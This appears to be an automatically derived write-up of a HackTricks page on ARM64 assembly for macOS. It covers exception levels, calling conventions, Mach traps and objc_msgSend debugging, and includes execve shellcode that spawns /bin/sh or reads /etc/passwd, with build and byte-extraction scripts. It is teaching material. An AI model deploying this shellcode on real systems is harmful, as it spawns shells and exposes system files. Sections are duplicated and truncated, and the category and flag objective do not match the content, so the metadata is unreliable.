# Introduction to ARM64v8

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1924DEDBA0C643E7`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `registry_analysis`
**Platform:** Unknown
**Difficulty:** 

## Description

In ARMv8 architecture, execution levels, known as Exception Levels (ELs), define the privilege level and capabilities of the execution environment. There are four exception levels, ranging from EL0 to EL3, each serving a different purpose: 1. EL0 - User Mode: This is the least-privileged level and is used for executing regular application code. Applications running at EL0 are isolated from each other and from the system software, enhancing security and stability. 2. EL1 - Operating System Kernel Mode: Most operating system kernels run at this level. EL1 has more privileges than EL0 and can access system resources, but with some restrictions to ensure system integrity. 3. EL2 - Hypervisor Mod

## Concept

In ARMv8 architecture, execution levels, known as Exception Levels (ELs), define the privilege level and capabilities of the execution environment. There are four exception levels, ranging from EL0 to EL3, each serving a different purpose: 1. EL0 - User Mode: This is the least-privileged level and is used for executing regular application code. Applications running at EL0 are isolated from each other and from the system software, enhancing security and stability. 2. EL1 - Operating System Kernel Mode: Most operating system kernels run at this level. EL1 has more privileges than EL0 and can access system resources, but with some restrictions to ensure system integrity. 3. EL2 - Hypervisor Mod

## Objective

Reproduce the documented solution for Introduction to ARM64v8 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Function Prologue
- Function Epilogue
- AARCH32 Execution State
- Mach Traps

## Tools

objdump, file

## Phases

### analysis: **Function Prologue**

1. Save the link register and frame pointer to the stack: {% code overflow="wrap" %} 2. Set up the new frame pointer: mov x29, sp (sets up the new frame pointer for the current function) 3. Allocate space on the stack for local variables (if needed): sub sp, sp, (where is the number of bytes needed)

Documented artifact:
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer

### analysis: **Function Epilogue**

1. Deallocate local variables (if any were allocated): add sp, sp, 2. Restore the link register and frame pointer: {% code overflow="wrap" %} 3. Return: ret (returns control to the caller using the address in the link register)

Documented artifact:
ldp x29, x30, [sp], #16  ; load pair x29 and x30 from the stack and increment the stack pointer

### analysis: AARCH32 Execution State

Armv8-A support the execution of 32-bit programs. AArch32 can run in one of two instruction sets: A32 and T32 and can switch between them via interworking.\ Privileged 64-bit programs can schedule the execution of 32-bit programs by executing a exception level transfer to the lower privileged 32-bit.\ Note that the transition from 64-bit to 32-bit occurs with a lower of the exception level (for example a 64-bit program in EL1 triggering a program in EL0). This is done by setting the bit 4 of SPS

Documented artifact:
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8

### analysis: Mach Traps

Check out in syscall\_sw.c the mach_trap_table and in mach\_traps.h the prototypes. The mex number of Mach traps is MACH_TRAP_TABLE_COUNT = 128. Mach traps will have x16 < 0, so you need to call the numbers from the previous list with a minus: _kernelrpc_mach_vm_allocate_trap is -10. You can also check libsystem_kernel.dylib in a disassembler to find how to call these (and BSD) syscalls: {% code overflow="wrap" %} {% hint style="success" %} Sometimes it's easier to check the decompiled code from

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

### analysis: objc\_msgSend

It's super common to find this function used in Objective-C or Swift programs. This function allows to call a method of an objective-C object. Parameters (more info in the docs): x0: self -> Pointer to the instance x1: op -> Selector of the method x2... -> Rest of the arguments of the invoked method So, if you put breakpoint before the branch to this function, you can easily find what is invoked in lldb with (in this example the object calls an object from NSConcreteTask that will run a command)

```bash
# Right in the line were objc_msgSend will be called
(lldb) po $x0

(lldb) x/s $x1
0x1736d3a6e: "launch"

(lldb) po [$x0 launchPath]
/bin/sh

(lldb) po [$x0 arguments]
(
-c,
whoami
)
```

### exploitation: Shellcodes

To compile: To extract the bytes: For newer macOS: C code to test the shellcode

```bash
as -o shell.o shell.s
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib

# You could also use this
ld -o shell shell.o -syslibroot $(xcrun -sdk macosx --show-sdk-path) -lSystem
```

### exploitation: Shellcodes (command 2)

To compile: To extract the bytes: For newer macOS: C code to test the shellcode

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done
```

### exploitation: Shellcodes (command 3)

To compile: To extract the bytes: For newer macOS: C code to test the shellcode

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/fc0742e9ebaf67c6a50f4c38d59459596e0a6c5d/helper/extract.sh
for s in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n $s | awk '{for (i = 7; i > 0; i -= 2) {printf "\\x" substr($0, i, 2)}}'
done
```

### exploitation: Shell

Taken from here and explained. {% tabs %} {% tab title="with adr" %} {% tab title="with stack" %} {% tab title="with adr for linux" %} {% endtabs %}

Documented artifact:
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:    
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.    
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"

### exploitation: Shell (command 2)

Taken from here and explained. {% tabs %} {% tab title="with adr" %} {% tab title="with stack" %} {% tab title="with adr for linux" %} {% endtabs %}

Documented artifact:
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    ; We are going to build the string "/bin/sh" and place it on the stack.
    
    mov  x1, #0x622F  ; Move the lower half of "/bi" into x1. 0x62 = 'b', 0x2F = '/'.
    movk x1, #0x6E69, lsl #16 ; Move the next half of "/bin" into x1, shifted left by 16. 0x6E = 'n', 0x69 = 'i'.
    movk x1, #0x732F, lsl #32 ; Move the first half of "/sh" into x1, shifted left by 32. 0x73 = 's', 0x2F = '/'.
    movk x1, #0x68, lsl #48   ; Move the last part of "/sh" into x1, shifted left by 48. 0x68 = 'h'.

    str  x1, [sp, #-8] ; Store the value of x1 (the "/bin/sh" string) at the location `sp - 8`.

    ; Prepare arguments for the execve syscall.
    
    mov  x1, #8       ; Set x1 to 8.
    sub  x0, sp, x1   ; Subtract x1 (8) from the stack pointer (sp) and store the result in x0. This

### exploitation: Shell (command 3)

Taken from here and explained. {% tabs %} {% tab title="with adr" %} {% tab title="with stack" %} {% tab title="with adr for linux" %} {% endtabs %}

Documented artifact:
; From https://8ksec.io/arm64-reversing-and-exploitation-part-5-writing-shellcode-8ksec-blogs/
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:    
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.    
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"

### analysis: Read with cat

The goal is to execute execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL), so the second argument (x1) is an array of params (which in memory these means a stack of the addresses).

Documented artifact:
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the execve syscall
    sub sp, sp, #48        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, cat_path
    str x0, [x1]           ; Store the address of "/bin/cat" as the first argument
    adr x0, passwd_path    ; Get the address of "/etc/passwd"
    str x0, [x1, #8]       ; Store the address of "/etc/passwd" as the second argument
    str xzr, [x1, #16]     ; Store NULL as the third argument (end of arguments)
    
    adr x0, cat_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall

cat_path: .asciz "/bin/cat"
.align 2
passwd_path: .asciz "/etc/passwd"

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
